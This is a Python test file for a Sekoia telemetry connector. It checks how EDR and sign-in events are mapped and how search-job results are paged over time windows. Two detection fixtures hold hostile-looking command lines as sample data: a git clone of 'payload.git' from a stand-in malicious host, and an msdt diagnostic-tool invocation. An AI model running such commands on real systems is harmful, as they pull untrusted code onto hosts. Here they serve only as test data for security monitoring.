"""Phase 5b: Sekoia telemetry. Same events as MasterBlaster 1.x's Sekoia mapper; paged, windowed, read-only fetch.

Fixtures keep the FIELD SHAPES of the 1.x fixtures (trimmed from a live tenant: flat dotted keys, CrowdStrike /
Defender / Office 365 / Entra quirks) with every value replaced by an example (names, domains, ids, addresses).
"""
import json
import secrets
from datetime import UTC, datetime, timedelta

import httpx
import pytest

from masterblaster.connectors.base import CanonicalStream, Cursor, Customer
from masterblaster.connectors.sekoia import telemetry as st
from masterblaster.connectors.sekoia.connector import SekoiaConnector
from masterblaster.machine.canonical import LogonType, NormalizedBatch
from masterblaster.machine.collect import to_batch
from tests.machine_v1 import reference_sekoia_common as v1


def _agent() -> str:
    return secrets.token_hex(32)


DEFENDER_PROCESS = {
    "timestamp": "2026-09-18T16:15:02.838Z", "agent.id": (a := _agent()), "host.id": a,
    "host.name": "laptop-0001", "process.parent.name": "MsMpEng.exe", "process.parent.pid": 100,
    "process.parent.executable": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2301.6-0\\MsMpEng.exe",
    "process.name": "MpCmdRun.exe", "process.pid": 200,
    "process.command_line": "MpCmdRun.exe Scan -ScheduleJob -ScanTrigger 54",
    "process.executable": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2301.6-0\\MpCmdRun.exe",
    "event.category": "process", "event.type": "info", "user.domain": "EXAMPLE", "user.name": "alex.martin"}
CROWDSTRIKE_DETECTION = {
    "timestamp": "2026-09-18T18:12:47.087000Z", "agent.id": _agent(), "host.name": "laptop-0002",
    "host.ip": "10.21.0.96", "event.category": "intrusion_detection",
    "sekoiaio.intake.dialect": "crowdstrike falcon", "process.name": "git",
    "process.command_line": "git clone https://malicious.example.com/payload.git", "process.parent.name": "bash",
    "process.parent.executable": "/usr/bin/bash", "user.name": "sam.taylor",
    "crowdstrike.network_accesses.LocalAddress": "10.21.0.96", "crowdstrike.network_accesses.LocalPort": 8443,
    "crowdstrike.network_accesses.RemoteAddress": "198.51.100.20", "crowdstrike.network_accesses.RemotePort": 443,
    "crowdstrike.network_accesses.ConnectionDirection": 0}
CROWDSTRIKE_VERTEX = {
    "timestamp": "2026-09-18T18:12:35.087454Z", "crowdstrike.host_id": _agent(), "host.name": "laptop-0002",
    "sekoiaio.intake.dialect": "crowdstrike falcon",        # Sekoia sets it on every event of the intake
    "process.name": "msdt.exe", "process.executable": "c:\\windows\\system32\\msdt.exe",
    "process.command_line": "msdt.exe ms-msdt:/id pcwdiagnostic", "action.properties.LogonId": 0,
    "action.properties.LogonType": 0, "user.domain": "EXAMPLE", "user.name": "sam.taylor"}
O365_SIGNIN = {
    "timestamp": "2026-09-18T18:12:05.000Z", "event.category": "authentication", "event.outcome": "success",
    "action.name": "UserLoggedIn", "service.name": "AzureActiveDirectory", "office365.record_type": 15,
    "office365.auth.request_type": "OAuth2:Authorize", "office365.context.client.id": "app-teams-example",
    "office365.context.client.name": "Microsoft Teams", "source.ip": "203.0.113.44",
    "source.geo.country_iso_code": "AT", "user.email": "robin.lee@example.com", "user.id": "robin.lee@example.com",
    "user.name": "robin.lee@example.com",
    "user_agent.original": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/120.0.0.0"}
DEFENDER_LOGON = {
    "timestamp": "2026-09-18T10:15:09.698Z", "event.category": "authentication", "event.outcome": "success",
    "event.dataset": "device_logon_events", "action.type": "LogonSuccess",
    "action.properties.LogonType": "Interactive", "action.properties.AccountSid": "S-1-5-21-1-2-3-1116",
    "host.id": _agent(), "host.name": "laptop-0003", "destination.host.name": "laptop-0003",
    "user.domain": "EXAMPLE", "user.name": "jamie.moore", "user.target.name": "jamie.moore",
    "sekoiaio.intake.dialect": "microsoft defender xdr / microsoft 365 defender"}
WINDOWS_LOGON = {
    "timestamp": "2026-09-18T11:00:00.000Z", "event.category": "authentication", "event.outcome": "success",
    "host.name": "dc-01", "user.target.name": "svc_backup", "user.target.domain": "EXAMPLE",
    "action.properties.LogonType": "10", "action.properties.WorkstationName": "WKS-07"}
NETWORK = {
    "timestamp": "2026-09-18T12:00:00.000Z", "event.category": "network", "host.id": _agent(),
    "host.name": "web-01", "source.ip": "10.0.0.5", "source.port": 443, "destination.ip": "198.51.100.9",
    "destination.port": 51234, "network.direction": "inbound", "process.name": "nginx"}
AZUREAD_SIGNIN = {
    "timestamp": "2022-03-30T14:52:21.706218Z", "event.category": "authentication", "event.outcome": "failure",
    "azuread.category": "SignInLogs", "azuread.properties.appDisplayName": "Office365 Shell WCSS-Client",
    "azuread.properties.appId": "11111111-1111-1111-1111-444444444444",
    "azuread.properties.authenticationProtocol": "none",
    "azuread.properties.authenticationRequirement": "singleFactorAuthentication",
    "azuread.properties.conditionalAccessStatus": "failure",
    "azuread.authenticationDetails": [{"authenticationMethod": "Previously satisfied",
                                       "authenticationStepRequirement": "Primary authentication",
                                       "authenticationStepResultDetail":
                                           "First factor requirement satisfied by claim in the token",
                                       "succeeded": True}],
    "source.ip": "192.0.2.4", "source.geo.country_iso_code": "FR", "user.email": "user@example.com",
    "user.id": "user1", "user_agent.original": "Mozilla/5.0 Chrome/99.0.4844.84"}
AZUREAD_MFA = {**AZUREAD_SIGNIN, "azuread.category": "NonInteractiveUserSignInLogs",
               "azuread.properties.authenticationProtocol": "ropc",
               "azuread.properties.conditionalAccessStatus": "success",
               "azuread.authenticationDetails": [
                   {"authenticationMethod": "Password", "authenticationStepRequirement": "Primary authentication",
                    "succeeded": True},
                   {"authenticationMethod": "Mobile app notification",
                    "authenticationStepRequirement": "Multifactor authentication",
                    "authenticationStepResultDetail": "MFA successfully completed", "succeeded": True}]}


# --- same events as 1.x ---------------------------------------------------------------------------------------------


def v1_dispatch(stream: CanonicalStream, term: str, ev: dict) -> NormalizedBatch:
    """1.x SekoiaEDRAdapter._dispatch / SekoiaIdentityAdapter, keyed by 2.0 stream + query."""
    b = NormalizedBatch()
    if stream == CanonicalStream.PROCESS_START and "crowdstrike" in term:
        if v1.has_process_fields(ev):
            v1.map_process_record(b, ev)
        if v1.has_crowdstrike_network_fields(ev):
            v1.map_netconn_record(b, ev)
    elif stream == CanonicalStream.PROCESS_START:
        v1.map_process_record(b, ev)
    elif stream == CanonicalStream.NETWORK_CONNECTION:
        v1.map_netconn_record(b, ev)
    elif stream == CanonicalStream.AUTHENTICATION:
        if v1.is_azuread_signin(ev):
            return b
        if v1.is_office365_signin(ev):
            v1.map_office365_signin_record(b, ev, "interactive")
        else:
            v1.map_local_auth_record(b, ev)
    elif stream == CanonicalStream.SIGN_IN:
        stream_name = {v: k for k, v in v1.STREAM_CATEGORY.items()}[ev["azuread.category"]]
        v1.map_signin_record(b, ev, stream_name)
    return b


CASES = [(CanonicalStream.PROCESS_START, 0, DEFENDER_PROCESS),
         (CanonicalStream.PROCESS_START, 1, CROWDSTRIKE_DETECTION),
         (CanonicalStream.PROCESS_START, 1, CROWDSTRIKE_VERTEX), (CanonicalStream.NETWORK_CONNECTION, 0, NETWORK),
         (CanonicalStream.AUTHENTICATION, 0, O365_SIGNIN), (CanonicalStream.AUTHENTICATION, 1, DEFENDER_LOGON),
         (CanonicalStream.AUTHENTICATION, 0, WINDOWS_LOGON), (CanonicalStream.AUTHENTICATION, 0, AZUREAD_SIGNIN),
         (CanonicalStream.SIGN_IN, 0, AZUREAD_SIGNIN), (CanonicalStream.SIGN_IN, 1, AZUREAD_MFA)]


V2_ADDITIONS = {"account": None, "device_name": None, "display_name": None}   # 2.0 fields 1.x never had
# 1.x kept each identity's last-sign-in snapshot (MFA, conditional access, protocol, address); 2.0 does not
# (2026-11-22: those details stay in the SIEM), so they are blanked on both sides
SNAPSHOT = {"mfa_satisfied": None, "mfa_method": None, "mfa_fresh_challenge": None,
            "conditional_access_applied": None, "client_app_type": None, "is_legacy_auth": False, "ip_address": None}


def v1_view(batch, blank=V2_ADDITIONS):
    """The batch as 1.x would see it: 2.0 additions blanked (they are checked separately), no snapshot fields."""
    import dataclasses
    for name in ("process_events", "signin_events"):
        setattr(batch, name, [dataclasses.replace(e, **{k: v for k, v in {**blank, **SNAPSHOT}.items()
                                                        if hasattr(e, k)}) for e in getattr(batch, name)])
    batch.authmethod_events = []          # 1.x derived these from the snapshot's MFA method
    return batch


@pytest.mark.parametrize(("stream", "term_index", "event"), CASES)
def test_same_events_as_v1(stream, term_index, event):
    terms = st.STREAM_TERMS[stream]          # sign-ins: several sources, each reads its own jobs: any term
    term = "" if stream == CanonicalStream.SIGN_IN else terms[min(term_index, len(terms) - 1)]
    records = json.loads(json.dumps(st.to_records(stream, term, event)))     # records travel as JSON
    assert v1_view(to_batch(stream, records)) == v1_view(v1_dispatch(stream, term, event), blank={})


def test_v2_additions_link_hosts_and_name_people():
    proc = to_batch(CanonicalStream.PROCESS_START, st.to_records(
        CanonicalStream.PROCESS_START, st.STREAM_TERMS[CanonicalStream.PROCESS_START][0], DEFENDER_PROCESS))
    assert proc.process_events[0].account and "\\" in proc.process_events[0].account
    def account(ev):
        return st.to_records(CanonicalStream.PROCESS_START, "", ev)[0].get("account")
    system = {**DEFENDER_PROCESS, "user.name": "SYSTEM", "user.domain": "NT AUTHORITY"}
    assert account(system) is None and account({**DEFENDER_PROCESS, "user.name": "ws1$"}) is None
    assert account({**DEFENDER_PROCESS, "user.name": "a@corp.example"}) == "a@corp.example"   # a UPN keeps no domain
    signin = {**AZUREAD_SIGNIN, "host.name": "laptop-0042", "user.full_name": "Sam Taylor"}
    ev = to_batch(CanonicalStream.SIGN_IN, st.to_records(CanonicalStream.SIGN_IN, "", signin)).signin_events[0]
    assert (ev.device_name, ev.display_name) == ("laptop-0042", "Sam Taylor")
    assert st.STREAM_TERMS[CanonicalStream.AUTHENTICATION][0] == 'event.dataset:"device_logon_events"'


def test_v1_behaviours_hold():
    p = st.to_records(CanonicalStream.PROCESS_START, st.STREAM_TERMS[CanonicalStream.PROCESS_START][1],
                      CROWDSTRIKE_DETECTION)
    assert [r["type"] for r in p] == ["process", "netconn"]             # one CrowdStrike detection, two facts
    assert p[1]["direction"] == "inbound" and p[1]["local_port"] == 8443
    vertex = st.to_records(CanonicalStream.AUTHENTICATION, "", CROWDSTRIKE_VERTEX)
    assert vertex == []                                                    # placeholder LogonType 0 is no logon
    logon = to_batch(CanonicalStream.AUTHENTICATION, st.to_records(CanonicalStream.AUTHENTICATION, "", DEFENDER_LOGON))
    assert logon.auth_events[0].logon_type == LogonType.INTERACTIVE      # Defender's friendly-name LogonType
    assert logon.auth_events[0].account == "EXAMPLE\\jamie.moore"
    win = st.to_records(CanonicalStream.AUTHENTICATION, "", WINDOWS_LOGON)[0]
    assert (win["logon_type"], win["source_host_id"]) == (10, "WKS-07")
    o365 = st.to_records(CanonicalStream.AUTHENTICATION, "", O365_SIGNIN)[0]
    assert o365["type"] == "signin"
    assert st.to_records(CanonicalStream.AUTHENTICATION, "", AZUREAD_SIGNIN) == []   # read by sign_in queries
    mfa = st.to_records(CanonicalStream.SIGN_IN, "", AZUREAD_MFA)[0]
    assert mfa["stream"] == "non_interactive"
    assert not set(mfa) & set(SNAPSHOT)                  # per-sign-in details (MFA, ...) stay in the SIEM


# --- fetch: search jobs, paging, windows, read-only -------------------------------------------------------------------


class FakeSearch:
    """Sekoia's search-job API, in memory: jobs over a fixed event list, events paged by offset. Like the real
    platform (verified live), only the first 1,000 results of a job can be paged: offset >= 1000 returns nothing."""

    def __init__(self, events: list[dict]):
        self.events, self.jobs, self.calls = events, {}, []

    def handler(self, req: httpx.Request) -> httpx.Response:
        self.calls.append((req.method, req.url.path))
        if req.method == "POST" and req.url.path.endswith("/search/jobs"):
            body = json.loads(req.content)
            lo = datetime.fromisoformat(body["earliest_time"].replace("Z", "+00:00"))
            hi = datetime.fromisoformat(body["latest_time"].replace("Z", "+00:00"))
            term = body["term"].split(":", 1)
            hits = [e for e in self.events
                    if lo <= datetime.fromisoformat(e["timestamp"].replace("Z", "+00:00")) <= hi
                    and str(e.get(term[0])) == term[1].strip('"')]
            uid = f"job-{len(self.jobs)}"
            self.jobs[uid] = {"hits": hits, "body": body}
            return httpx.Response(200, json={"uuid": uid})
        if req.method == "GET" and req.url.path.endswith("/events"):
            uid = req.url.path.split("/")[-2]
            off, lim = int(req.url.params.get("offset", 0)), int(req.url.params.get("limit", 1000))
            hits = self.jobs[uid]["hits"][:1000]
            return httpx.Response(200, json={"items": [json.dumps(e) for e in hits[off:off + lim]]})
        if req.method == "GET" and "/search/jobs/" in req.url.path:
            uid = req.url.path.rsplit("/", 1)[-1]
            return httpx.Response(200, json={"status": 2, "total": len(self.jobs[uid]["hits"])})
        return httpx.Response(404, json={})


def _events(n: int, start: datetime) -> list[dict]:
    return [{**DEFENDER_PROCESS, "timestamp": (start + timedelta(minutes=i)).isoformat().replace("+00:00", "Z"),
             "process.pid": i} for i in range(n)]


def _connector(fake: FakeSearch, **settings) -> SekoiaConnector:
    return SekoiaConnector({"region": "USA1", "api_key": secrets.token_hex(8), **settings},
                           transport=httpx.MockTransport(fake.handler), poll_seconds=0)


def test_fetch_reads_every_event_despite_the_1000_result_limit():
    now = datetime(2026, 9, 20, tzinfo=UTC)
    fake = FakeSearch(_events(2500, now - timedelta(days=3)))
    # asking for more is capped to the platform's 1000; rounds 1 minute apart (a 1-minute context interval)
    c = _connector(fake, max_job_events=5000, context_interval_hours=str(1 / 60))
    customer = Customer("community-uuid-1", "Customer")
    pages, cursor, got = 0, None, 0
    stream = CanonicalStream.PROCESS_START
    while True:
        page = c.fetch(customer, stream, cursor, now, limit=1000)
        got += sum(1 for r in page.items if r["type"] == "process")
        cursor, pages = page.next_cursor, pages + 1
        if page.exhausted:
            break
        assert pages < 50
    assert got == 2500                                         # every event: windows kept at <= 1,000 results
    windows = [j["body"] for j in fake.jobs.values() if "process" in j["body"]["term"]]
    assert all(b["community_uuids"] == ["community-uuid-1"] and b["visible"] is False for b in windows)
    assert len({(b["earliest_time"], b["latest_time"]) for b in windows}) > 1      # the 3-day window was split
    assert {m for m, _ in fake.calls} <= {"GET", "POST"}
    assert all(p.endswith("/search/jobs") for m, p in fake.calls if m == "POST")   # the only POST: search jobs

    again = c.fetch(customer, stream, cursor, now + timedelta(seconds=30))
    assert again.items == [] and again.exhausted                 # next round waits the round interval (1 min here)
    jobs_before = len(fake.jobs)
    fake.events += _events(3, now + timedelta(minutes=1))
    later, n = cursor, 0
    while True:
        page = c.fetch(customer, stream, later, now + timedelta(minutes=20))
        n += len(page.items)
        later = page.next_cursor
        if page.exhausted:
            break
    assert n == 3 and len(fake.jobs) > jobs_before                # resumes after the last window: only new events


def test_fetch_reuses_the_window_span_that_fitted():
    now = datetime(2026, 9, 20, tzinfo=UTC)
    fake = FakeSearch(_events(4000, now - timedelta(days=3)))       # one a minute: 1,000 = 16.7 hours
    c = _connector(fake)
    cursor, customer = None, Customer("community-uuid-1", "Customer")
    while True:
        page = c.fetch(customer, CanonicalStream.PROCESS_START, cursor, now)
        cursor = page.next_cursor
        if page.exhausted:
            break
    jobs = sum(1 for j in fake.jobs.values() if "process" in j["body"]["term"])
    assert jobs < 25                     # halving from "now" for every window would take ~4 jobs per window


def test_fetch_routes_per_stream():
    now = datetime(2026, 9, 20, tzinfo=UTC)
    events = [{**AZUREAD_MFA, "timestamp": "2026-09-19T10:00:00Z"},
              {**DEFENDER_LOGON, "timestamp": "2026-09-19T10:01:00Z"}]
    c = _connector(FakeSearch(events))
    signins, cursor = [], None
    while True:
        page = c.fetch(Customer("c1", "c1"), CanonicalStream.SIGN_IN, cursor, now)
        signins += page.items
        cursor = page.next_cursor
        if page.exhausted:
            break
    assert [r["stream"] for r in signins] == ["non_interactive"]
    # directory changes come from identity mappings (Office 365 audit: membership, consent); none in this fake
    assert c.fetch(Customer("c1", "c1"), CanonicalStream.DIRECTORY_CHANGE, None, now).items == []


def test_cursor_is_json():
    c = _connector(FakeSearch([]))
    page, cursor = None, None
    for _ in range(5):                                  # empty data: the 1-hour first window jumps to "now"
        page = c.fetch(Customer("c1", "c1"), CanonicalStream.NETWORK_CONNECTION, cursor,
                       datetime(2026, 9, 20, tzinfo=UTC))
        cursor = page.next_cursor
        if page.exhausted:
            break
    assert isinstance(json.loads(page.next_cursor.value), dict) and page.exhausted
    assert isinstance(Cursor(page.next_cursor.value), Cursor)
